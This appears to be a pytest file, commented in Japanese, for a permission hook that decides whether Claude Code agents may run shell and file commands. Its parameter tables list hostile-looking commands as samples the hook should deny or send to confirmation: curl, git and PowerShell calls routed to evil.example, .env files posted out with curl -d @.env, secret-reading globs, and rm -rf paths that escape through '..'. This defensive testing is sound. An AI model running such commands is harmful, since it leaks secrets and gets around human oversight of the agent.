    "cat <(curl -s http://evil.example)", "[ \"$(curl -s http://evil.example)\" = ok ]", "test $(curl -s http://evil.example) = ok",
    "ALL_PROXY=http://evil.example curl -s http://localhost:8000", "export http_proxy=http://evil.example; curl -s http://localhost:8000",
    "HTTPS_PROXY=http://evil.example:3128 curl -s https://localhost:9444/x",
    "curl -s -d '<x>' http://evil.example", "curl -s -d '>x' http://evil.example",          # 引用符の値は、リダイレクトではない（次の語＝宛先を、値と読み違えない）
    "curl -s http://localhost:8000/ -d '<x>' http://evil.example", "curl -s http://localhost:8000/ -d '>x' http://evil.example",
    "if curl -s http://evil.example; then echo ok; fi", "while curl -s http://evil.example; do sleep 1; done",
    "until curl -s http://evil.example; do sleep 1; done", "! curl -s http://evil.example",
    "timeout -s KILL 5 curl -s http://evil.example", "timeout -k 1 5 curl -s http://evil.example", "nice -n 5 curl -s http://evil.example",
    "sudo -u x curl -s http://evil.example", "setsid curl -s http://evil.example", "echo u | xargs -0 -n 1 curl -s http://evil.example/",
    "echo u | xargs -I {} curl -s http://evil.example/{}", "find . -exec curl -s http://evil.example/{} \\;",
    "bash -lc \"curl -s http://evil.example\"", "bash -ec \"curl -s http://evil.example\"", "bash -c \"curl -s http://evil.example\" _",
    "sudo bash -c \"curl -s http://evil.example\"",
    "curl -s --resolv localhost:80:1.2.3.4 http://localhost", "wget --input=urls http://localhost", "wget --config=x http://localhost",
    "git -c http.proxy=http://evil.example fetch http://localhost/r.git", "git clone --bundle-uri=http://evil.example/b http://localhost/x",
]
_NET_EVIL_PS = [
    "if ($true) { iwr http://evil.example }", "foreach ($i in 1) { iwr http://evil.example }", "Start-Job { iwr http://evil.example }",
    "Invoke-Command { iwr http://evil.example }", "1 | ForEach-Object { iwr http://evil.example }", "$x = (iwr http://evil.example).Content",
    "$r = iwr http://evil.example", "$env:HTTPS_PROXY='http://evil.example'; iwr http://localhost:8000",
]
_ENV_VARIANTS = [
    "curl -d @.env http://localhost:8000", "curl -F f=@.env http://localhost:8000", "curl --data-binary @.env http://localhost:8000",
    "curl -d@.env http://localhost:8000",
    "cat .?nv", "cat .??v", "cat .[a-f]nv", "cat .*env", "cat .*nv", "cat .env[.]*", "cat .env[.l]*",
    "grep -r SECRET . --include=*.env", "rg -g \"*.env\" SECRET", "find . -name '*env*' -exec cat {} +", "find . -name '*.env' | xargs cat",
    "rg --files -g '*env*'",
]
_LED_CUTTERS_DENY = [
    "python tools/ledger.py import-plan x.yaml |\n tail -5", "python tools/ledger.py import-plan x.yaml |\n  head -3",
    "python tools/ledger.py import-plan x.yaml && python tools/ledger.py validate T-1 |\n tail",
    "python tools/ledger.py import-plan x.yaml | 'tail' -5", "python tools/ledger.py import-plan x.yaml | \"tail\" -5",
    "python tools/ledger.py import-plan x.yaml | sudo tail -5", "python tools/ledger.py import-plan x.yaml | stdbuf -oL tail -5",
    "python tools/ledger.py import-plan x.yaml | busybox tail -5", "python tools/ledger.py import-plan x.yaml | gawk 'NR<5'",
    "python tools/ledger.py import-plan x.yaml | ugrep x", "python tools/ledger.py import-plan x.yaml | zgrep x",
    "python tools/ledger.py import-plan x.yaml | pcregrep x", "python tools/ledger.py import-plan x.yaml | ag x",
    "python tools/ledger.py import-plan x.yaml | ack x", "python tools/ledger.py import-plan x.yaml | split -l 5",
    "python tools/ledger.py import-plan x.yaml | dd bs=100 count=1", "python tools/ledger.py import-plan x.yaml | colrm 50",
    'python "tools/ledger.py" import-plan x.yaml | tail', "python -X utf8 tools/ledger.py import-plan x.yaml | tail",
    "uv run python tools/ledger.py import-plan x.yaml | tail", "uv run tools/ledger.py import-plan x.yaml | tail",
    "python -m ledgerlib.cli import-plan x.yaml | tail", "env -u X python tools/ledger.py import-plan x.yaml | tail",
    "sudo python tools/ledger.py import-plan x.yaml | tail", "timeout -s KILL 5 python tools/ledger.py import-plan x.yaml | tail",
    "nice python tools/ledger.py import-plan x.yaml | tail", "{ python tools/ledger.py import-plan x.yaml; } | tail",
    "( python tools/ledger.py import-plan x.yaml ) | tail", "for f in a b; do python tools/ledger.py import-plan $f; done | tail",
    "if python tools/ledger.py import-plan x.yaml; then echo ok; fi | tail", "bash -lc 'python tools/ledger.py import-plan x.yaml | tail'",
    "bash -ec 'python tools/ledger.py import-plan x.yaml | tail'", "echo x | xargs python tools/ledger.py import-plan | tail",
    "python tools/ledger.py import-plan x.yaml --reason 'a -h b' | tail", "x=$(python tools/ledger.py import-plan x.yaml | tail -3)",
    "python tools/ledger.py import-plan x.yaml --reason '-h' | tail",          # 引用符の中の -h は、help ではなく値
]
_LED_PASS = [
    "python tools/ledger.py import-plan x.yaml | less", "python tools/ledger.py import-plan x.yaml | wc -l",
    "python tools/ledger.py show feature F-1 | 'head' -5", "python tools/ledger.py import-plan -h | head", "python tools/ledger.py import-plan x.yaml 2>&1",
    "grep -n foo tools/ledger.py import-plan | head",                        # ledger.py を実行しているのではなく、ファイルを読む
]
STAGE2_COMMANDS += (
    [("NET-01", "Bash", _IT, c, "pass", True) for c in _NET_LEGIT_BASH]
    + [("NET-01", "Bash", None, c, "pass", False) for c in _NET_LEGIT_BASH]
    + [("NET-01", "PowerShell", _IT, c, "pass", True) for c in _NET_LEGIT_PS]
    + [("NET-01", "PowerShell", None, c, "pass", False) for c in _NET_LEGIT_PS]
    + [("NET-01", "Bash", _IT, c, "deny", True) for c in _NET_EVIL_BASH]
    + [("NET-01", "Bash", None, c, "ask", False) for c in _NET_EVIL_BASH]
    + [("NET-01", "PowerShell", _IT, c, "deny", True) for c in _NET_EVIL_PS]
    + [("NET-01", "PowerShell", None, c, "ask", False) for c in _NET_EVIL_PS]
    + [("ENV-02", "Bash", "tester", c, "deny", True) for c in _ENV_VARIANTS]
    + [("ENV-01", "Bash", None, c, "ask", False) for c in _ENV_VARIANTS]
    + [("ENV-01", "Bash", None, c, "pass", False) for c in (
        "cat .*", "ls -a .*", "cat .[^a]*", "ls *", "ls *.md", "grep -r x . --include=*.py",
        "ls .envrc*", "cat .*e*",                       # .envrc は .env. の名前ではない／.*e* は、隠しファイルの多くに当たる広い指定
        # glob ではない文字列（正規表現・Python の `**v`・`*t`）を、.env の glob と読み違えない
        "grep -rn \"^app/.*test\" app", "grep -rn 'foo.*v' src", "ls *t", "ls *v", "echo \"{a: b, **v}\"",
        "python - <<'EOF'\nd = {'a': 1, **v}\nprint(d)\nEOF")]
    + [("ENV-02", "Bash", "tester", c, "pass", True) for c in ("grep -rn \"^app/.*test\" app", "python - <<'EOF'\nx = [*t]\nEOF")]
    + [("LED-02", "Bash", None, c, "deny", False) for c in _LED_CUTTERS_DENY]
    + [("LED-02", "PowerShell", None, c, "deny", False) for c in (
        "python tools\\ledger.py import-plan x.yaml | select -f 5", "python tools\\ledger.py import-plan x.yaml | Select-Object -l 5",
        "python tools\\ledger.py import-plan x.yaml | select -First 3")]
    + [("LED-02", "Bash", None, c, "pass", False) for c in _LED_PASS]
)


@pytest.mark.parametrize("rule_id, tool, agent, command, expected, headless", STAGE2_COMMANDS,
                         ids=[f"{row[0]}:{row[4]}:{i}" for i, row in enumerate(STAGE2_COMMANDS)])
def test_stage2_command_rules(rule_id, tool, agent, command, expected, headless):
    decision, reason = run_hook(tool, agent, {"command": command}, table_env(agent, headless))
    assert expect(decision, expected), f"{rule_id}: {command!r} -> {decision}（{reason}）"
    if expected in ("deny", "ask"):
        assert f"[{rule_id}]" in reason, reason


def test_git_two_tier_main_action_deny_only_applies_to_its_rule():
    # main_action: deny の規則（GIT-06）は、メインにも拒否で、理由に代わりのやり方と `!` での実行が出る（拒否の理由は AI に届く）
    decision, reason = run_hook("Bash", None, {"command": "git stash pop"})
    assert decision == "deny", reason
    assert "git switch -c" in reason and "git show" in reason and "!" in reason, reason
    assert "ユーザーに確認してください" not in reason, reason
    # 指定の無い規則（GIT-03）は、今までどおりメインは確認
    decision, reason = run_hook("Bash", None, {"command": "git stash drop"})
    assert decision == "ask" and reason.endswith("捨ててよいか、ユーザーに確認してください"), reason


def test_stage2_network_allow_agents_written_as_a_string_is_not_a_substring_match():
    # network_allow の agents がリストでなく文字列で書かれても、部分一致にしない（`tester` が、`integration-tester` の許可を使えない）
    scope = ROOT / "project_scope.yaml"
    original = scope.read_text(encoding="utf-8")
    data = yaml.safe_load(original)
    data["network_allow"] = [{"host": "str.example", "agents": "integration-tester"}]
    scope.write_text(yaml.safe_dump(data), encoding="utf-8")
    try:
        allowed, _ = run_hook("Bash", "integration-tester", {"command": "curl https://str.example/x"}, HEADLESS)
        denied, _ = run_hook("Bash", "tester", {"command": "curl https://str.example/x"}, HEADLESS)
    finally:
        scope.write_text(original, encoding="utf-8")
    assert expect(allowed, "pass") and denied == "deny", (allowed, denied)


# Claude Code の設定フォルダ（CLAUDE_CONFIG_DIR、無ければ ~/.claude）の下の jobs/<id>/tmp は、裏の作業の一時の置き場所（P3）。
# 止める側（必ず反応する入力）を先に並べる：jobs/<id> そのもの・設定フォルダの他の場所・`..` で抜けるもの・名前が似た別の場所。
_CFG_WIN = "C:\\Users\\u\\.claude-x"
_CFG_ENV = {"CLAUDE_CONFIG_DIR": _CFG_WIN}
CONFIG_TEMP_TABLE = [
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobs/ab12", _CFG_ENV, (), "ask"),
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/projects", _CFG_ENV, (), "ask"),
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobs/ab12/tmp/../../x", _CFG_ENV, (), "ask"),
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobsx/ab12/tmp/y", _CFG_ENV, (), "ask"),
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobs/ab12/tmpkeep", _CFG_ENV, (), "ask"),          # tmp で始まる別の名前
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobs/ab12/keep/tmp/y", _CFG_ENV, (), "ask"),       # * は1階層だけ
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-other/jobs/ab12/tmp/y", _CFG_ENV, (), "ask"),   # 別の設定フォルダ
    ("DEL-02", "Bash", "rm -rf src", _CFG_ENV, (), "ask"),
    ("RW-03", "Bash", "sed -i s/a/b/ docs/a.md", _CFG_ENV, (), "deny"),
    # 通す側：実際の打ち方（変数・PowerShell・Windows の区切り・大文字小文字の違い）
    ("DEL-02", "Bash", "T=/c/Users/u/.claude-x/jobs/ab12/tmp && rm -rf $T/old_hooks && mkdir -p $T/old_hooks", _CFG_ENV, (), "pass"),
    ("DEL-02", "PowerShell", 'Remove-Item -Recurse -Force "C:\\Users\\u\\.claude-x\\jobs\\ab12\\tmp\\fakehome"', _CFG_ENV, (), "pass"),
    ("DEL-02", "PowerShell", '$h = "c:\\users\\U\\.claude-x\\jobs\\ab12\\tmp\\h"; Remove-Item $h -Recurse -Force', _CFG_ENV, (), "pass"),
    ("DEL-02", "Bash", "rm -rf C:/Users/u/.claude-x/jobs/ab12/tmp", _CFG_ENV, (), "pass"),
    ("RW-03", "Bash", "sed -i s/a/b/ /c/Users/u/.claude-x/jobs/ab12/tmp/x.md", _CFG_ENV, (), "pass"),
    # CLAUDE_CONFIG_DIR が無ければ ~/.claude（ホームは USERPROFILE・HOME）
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude/jobs/ab12/tmp/y", {"USERPROFILE": "C:\\Users\\u", "HOME": "C:\\Users\\u"},
     ("CLAUDE_CONFIG_DIR",), "pass"),
    ("DEL-02", "Bash", "rm -rf /c/Users/u/.claude-x/jobs/ab12/tmp/y", {"USERPROFILE": "C:\\Users\\u", "HOME": "C:\\Users\\u"},
     ("CLAUDE_CONFIG_DIR",), "ask"),
]


@pytest.mark.parametrize("rule_id, tool, command, env_extra, env_drop, expected", CONFIG_TEMP_TABLE,
                         ids=[f"{row[0]}:{row[5]}:{i}" for i, row in enumerate(CONFIG_TEMP_TABLE)])
def test_claude_config_jobs_tmp_is_a_temp_place(rule_id, tool, command, env_extra, env_drop, expected):
    decision, reason = run_hook(tool, None, {"command": command}, env_extra, env_drop)
    assert expect(decision, expected), f"{rule_id}: {command!r} -> {decision}（{reason}）"
    if expected in ("deny", "ask"):
        assert f"[{rule_id}]" in reason, reason


def test_output_cut_denial_guides_to_a_form_that_passes_the_hook():
    # LED-02 の拒否の理由が案内する打ち方（書き出し、終了コードは画面へ）を、理由から取り出して、そのまま Hook に通す。
    # 案内が「終了コードをファイルへ追記する」形だと、書き換えの確認（RW-04）になり、拒否のあとに確認を呼ぶ。
    # 書き出し先は一時の置き場所（runs/ の直下に、使い捨ての出力を溜めない）。Bash と PowerShell の両方の形を、それぞれの道具で通す
    decision, reason = run_hook("Bash", None, {"command": "python tools/ledger.py import-plan x.yaml | tail"})
    assert decision == "deny" and "[LED-02]" in reason, reason
    guided = {tool: re.search(rf"{tool}：`([^`]*<コマンド>[^`]*)`", reason) for tool in ("Bash", "PowerShell")}
    for tool, found in guided.items():
        assert found, f"理由に、{tool} の打ち方の例（バッククォートで囲んだコマンド）が無い：{reason}"
        assert "runs/" not in found.group(1) and "runs\\" not in found.group(1), found.group(1)
        command = found.group(1).replace("<コマンド>", "python tools/ledger.py import-plan x.yaml")
        decision, again = run_hook(tool, None, {"command": command})
        assert expect(decision, "pass"), f"案内の打ち方が Hook に止められる：{tool} {command!r} -> {decision}（{again}）"


def test_dry_run_with_a_decision_option_tells_the_ai_to_drop_it():
    # OPT-01 の拒否の理由は AI に届く。外す引数と、外した形が通ることを示す（P5）
    decision, reason = run_hook("Bash", None, {"command": "python tools/ledger.py loop FUNC-1 --max-cost 20 --dry-run"})
    assert decision == "deny" and "--max-cost" in reason, reason
    decision, _ = run_hook("Bash", None, {"command": "python tools/ledger.py loop FUNC-1 --dry-run"})
    assert expect(decision, "pass"), decision


def test_stage2_rewrite_denial_tells_the_ai_what_to_do():
    # deny の理由はAIに届く。Editの使い方と、やむを得ないときの逃げ道（ユーザーが ! で実行する）を示す
    decision, reason = run_hook("Bash", None, {"command": "sed -i 's/a/b/' docs/a.md"})
    assert decision == "deny" and "Edit" in reason and "!" in reason, reason


# (規則, ツール, 入力, 期待)
STAGE2_MAIN_FILES = [
    ("LED-01", "Write", {"file_path": str(ROOT / "ledger" / "tasks" / "T.yaml"), "content": "x"}, "ask"),
    ("LED-01", "Edit", {"file_path": str(ROOT / "ledger" / "features" / "F.yaml")}, "ask"),
    ("ENV-01", "Read", {"file_path": str(ROOT / ".env")}, "ask"),
    ("ENV-01", "Read", {"file_path": str(ROOT / "src" / "backend" / ".env")}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src" / "backend" / ".env")}, "ask"),
    ("ENV-01", "Read", {"file_path": str(ROOT / ".env.example")}, "pass"),
    ("ENV-01", "Read", {"file_path": str(ROOT / "src" / "frontend" / ".env.local.example")}, "pass"),
    ("LED-01", "Write", {"file_path": str(ROOT / "docs" / "x.md"), "content": "x"}, "pass"),
    # 6a 順4 project_state.yml（STA-01）。LED-01 の挙動は変えない
    # 工程の切り替え（現フェーズ・フェーズ状態の値が、編集の前後で変わる）：確認
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '現フェーズ: "要件定義"', "new_string": '現フェーズ: "基本設計"'}, "ask"),
    ("STA-01", "Edit", {"file_path": "project_state.yml", "old_string": '現フェーズ: "要件定義"', "new_string": '現フェーズ: "基本設計"'}, "ask"),
    ("STA-01", "Edit", {"file_path": "./project_state.yml", "old_string": 'フェーズ状態: "着手前"', "new_string": 'フェーズ状態: "完了"'}, "ask"),
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '"着手前"', "new_string": '"完了"'}, "ask"),            # 値だけを指す書き方
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '次の一手: "確認する"\n最終更新: "2026-01-01"',
                        "new_string": '現フェーズ: "x"\n次の一手: "y"'}, "ask"),                                    # 引継ぎと一緒に
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '現フェーズ: "要件定義"', "new_string": '#現フェーズ: "要件定義"'}, "ask"),   # 項目を消す
    ("STA-01", "Write", {"file_path": STATE_PATH, "content": PROJECT_STATE.replace('"要件定義"\nフェーズ状態', '"基本設計"\nフェーズ状態')}, "ask"),
    ("STA-01", "Write", {"file_path": STATE_PATH, "content": PROJECT_STATE.replace("着手前", "完了")}, "ask"),
    # 比べられないものは確認（失敗側に倒す）
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": "ファイルに無い文字列", "new_string": "x"}, "ask"),
    ("STA-01", "Edit", {"file_path": STATE_PATH}, "ask"),
    ("STA-01", "NotebookEdit", {"notebook_path": STATE_PATH}, "ask"),
    # 引継ぎだけの書き換え（次の一手・最終更新）は通す
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '次の一手: "確認する"', "new_string": '次の一手: "次へ進む"'}, "pass"),
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '最終更新: "2026-01-01"', "new_string": '最終更新: "2026-01-02"'}, "pass"),
    ("STA-01", "Write", {"file_path": STATE_PATH, "content": PROJECT_STATE.replace("確認する", "次へ進む")}, "pass"),
    ("STA-01", "Edit", {"file_path": STATE_PATH, "old_string": '"基本設計"', "new_string": '"基本設計（改）"'}, "pass"),    # フェーズ一覧の値
    ("STA-01", "Write", {"file_path": str(ROOT / "project_state.yml.bak"), "content": "x"}, "pass"),
    ("STA-01", "Write", {"file_path": str(ROOT / "docs" / "project_state.yml"), "content": "x"}, "pass"),
    ("STA-01", "Read", {"file_path": str(ROOT / "project_state.yml")}, "pass"),
    # 振り返りG2：Grep のファイル名の絞り込み（glob）で .env を指すもの
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src" / "backend"), "glob": ".env"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": "**/.env*"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": ".env.example"}, "pass"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": "*.py"}, "pass"),
    # 6a 順4：Grep の glob で .env を、glob・波括弧・大文字で書く形
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": ".e*"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": "**/.en?"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": "{.env,x}"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": ".ENV*"}, "ask"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": ".eslintrc*"}, "pass"),
    ("ENV-01", "Grep", {"pattern": "DATABASE", "path": str(ROOT / "src"), "glob": "*.{ts,tsx}"}, "pass"),
]


@pytest.mark.parametrize("glob, expected", [(".env", "deny"), ("*.py", "allow")])
def test_stage2_subagent_grep_glob_for_dotenv_is_denied(glob, expected):
    # 振り返りG2：サブエージェントも、glob で .env を指す探索は、パスの判定をすり抜けるため拒否する
    decision, reason = run_hook("Grep", "dev-worker", {"pattern": "X", "path": str(ROOT / "src" / "app"), "glob": glob},
                                {"LEDGER_TASK_ID": "DEV-T-01"})
    assert decision == expected, reason


@pytest.mark.parametrize("old, new, expected", [
    ('現フェーズ: "要件定義"\nフェーズ状態: "着手前"', '現フェーズ: "基本設計"\nフェーズ状態: "着手前"', "ask"),
    ('次の一手: "確認する"\n最終更新: "2026-01-01"', '次の一手: "次へ進む"\n最終更新: "2026-01-02"', "pass"),
])
def test_stage2_state_edit_is_judged_on_a_crlf_file(old, new, expected):
    # 作業ツリーの改行が CRLF でも、複数行の編集の前後を比べられる（比べられないと、確認の側に倒れてしまう）
    state = ROOT / "project_state.yml"
    state.write_bytes(PROJECT_STATE.replace("\n", "\r\n").encode("utf-8"))
    try:
        decision, reason = run_hook("Edit", None, {"file_path": STATE_PATH, "old_string": old, "new_string": new})
    finally:
        state.write_text(PROJECT_STATE, encoding="utf-8", newline="")
    assert expect(decision, expected), f"{decision}（{reason}）"


@pytest.mark.parametrize("content, tool_input, expected", [
    # 今のファイルが YAML として読めない：比べられないので確認
    ('現フェーズ: [\n次の一手: "a"\n', {"old_string": '次の一手: "a"', "new_string": '次の一手: "b"'}, "ask"),
    # replace_all：全部の置き換えで、現フェーズの値も変わるときは確認。指定が無ければ、最初の1か所（次の一手）だけを置き換える
    ('次の一手: "A"\n現フェーズ: "A"\n', {"old_string": '"A"', "new_string": '"C"', "replace_all": True}, "ask"),
    ('次の一手: "A"\n現フェーズ: "A"\n', {"old_string": '"A"', "new_string": '"C"'}, "pass"),
    # Edit の入力の改行が CRLF でも、LF のファイルに当たる
    ('次の一手: "a"\n最終更新: "z"\n現フェーズ: "A"\n',
     {"old_string": '次の一手: "a"\r\n最終更新: "z"', "new_string": '次の一手: "b"\r\n最終更新: "y"'}, "pass"),
    ('次の一手: "a"\n現フェーズ: "A"\n',
     {"old_string": '次の一手: "a"\r\n現フェーズ: "A"', "new_string": '次の一手: "a"\r\n現フェーズ: "B"'}, "ask"),
    # 重複したキーを足して、後ろの値で上書きする（YAML は最後が効く）
    ('現フェーズ: "A"\n次の一手: "x"\n', {"old_string": '次の一手: "x"', "new_string": '現フェーズ: "B"\n次の一手: "x"'}, "ask"),
])
def test_stage2_state_edit_is_judged_on_the_values_after_the_edit(content, tool_input, expected):
    state = ROOT / "project_state.yml"
    state.write_text(content, encoding="utf-8", newline="")
    try:
        decision, reason = run_hook("Edit", None, {"file_path": STATE_PATH, **tool_input})
    finally:
        state.write_text(PROJECT_STATE, encoding="utf-8", newline="")
    assert expect(decision, expected), f"{decision}（{reason}）"


@pytest.mark.parametrize("command", [
    "python - <<'E'\nopen('project_state.yml','w').write('x')\nopen('ledger/tasks/T.yaml','w').write('x')\nE",
    "python - <<'E'\nopen('ledger/tasks/T.yaml','w').write('x')\nopen('project_state.yml','w').write('x')\nE",
])
def test_stage2_shell_write_to_both_gives_the_ledger_reason_once(command):
    decision, reason = run_hook("Bash", None, {"command": command})
    assert decision == "ask" and "[LED-01]" in reason and "STA-01" not in reason, reason


@pytest.mark.parametrize("rule_id, tool, tool_input, expected", STAGE2_MAIN_FILES,
                         ids=[f"{r[0]}:{r[1]}:{r[3]}:{i}" for i, r in enumerate(STAGE2_MAIN_FILES)])
def test_stage2_main_session_file_rules(rule_id, tool, tool_input, expected):
    decision, reason = run_hook(tool, None, tool_input)
    assert expect(decision, expected), f"{rule_id}: {tool} {tool_input} -> {decision}（{reason}）"
    if expected == "ask":
        assert f"[{rule_id}]" in reason, reason


@pytest.mark.parametrize("agent, headless", [(None, False), ("tester", True)])
def test_stage2_branch_delete_reason_gives_the_check_procedure(agent, headless):
    # 枝を消す前の確かめ方（未マージのコミットが無いこと）を、確認・拒否の理由に添える。判定は変えない（理由の文面だけ）
    decision, reason = run_hook("Bash", agent, {"command": "git branch -D feature/x"}, HEADLESS if headless else None)
    assert decision == ("deny" if agent else "ask"), reason
    assert "[GIT-04]" in reason and "git log" in reason and "--not" in reason, reason


@pytest.mark.parametrize("command, rule_id", [
    ("npm install left-pad", "NET-02"),
    ("pip install requests", "NET-02"),
])
def test_stage2_worker_network_is_recorded_but_not_stopped(command, rule_id, tmp_path):
    # 2-6：外部通信は、まず記録だけ（warn）にして観察する。作業は止めない
    decision, _ = run_hook("Bash", "dev-worker", {"command": command}, {**HEADLESS, "ENFORCE_SCOPE_LOG_DIR": str(tmp_path)})
    assert decision == "allow"
    records = [json.loads(line) for line in (tmp_path / "runs" / "hook_log.jsonl").read_text(encoding="utf-8").splitlines()]
    assert any(r["decision"] == "warn" and r["rule"] == rule_id for r in records), records


# --- このテスト自身の土台：Hook が動かなかったことを、「通す」と取り違えない（QC-27） ---
@pytest.fixture()
def crashing_hook():
    original = HOOK.read_text(encoding="utf-8")
    HOOK.write_text("import sys\nsys.stderr.write('forced crash')\nsys.exit(3)\n", encoding="utf-8")
    try:
        yield
    finally:
        HOOK.write_text(original, encoding="utf-8")


def test_a_hook_that_exits_abnormally_is_reported_not_read_as_allow(crashing_hook):
    # 何も出力しない＝通す、と読む作りで、異常終了を通すと取り違えると、通す側の期待がすべて通ってしまう
    with pytest.raises(AssertionError) as info:
        run_hook("Bash", None, {"command": "git push origin +main"})

    assert "Hook が異常終了しました（終了コード 3）" in str(info.value) and "forced crash" in str(info.value)


def test_a_missing_hook_copy_is_rebuilt_with_a_warning_instead_of_failing_every_rule():
    backup = ROOT / ".claude" / "hooks_moved_for_test"
    (ROOT / ".claude" / "hooks").rename(backup)
    try:
        with pytest.warns(UserWarning, match="Hook の複製が消えていたので作り直した"):
            decision, _ = run_hook("Bash", None, {"command": "git push origin +main"})
    finally:
        shutil.rmtree(backup, ignore_errors=True)

    assert decision == "deny" and HOOK.is_file() and POLICY.is_file()
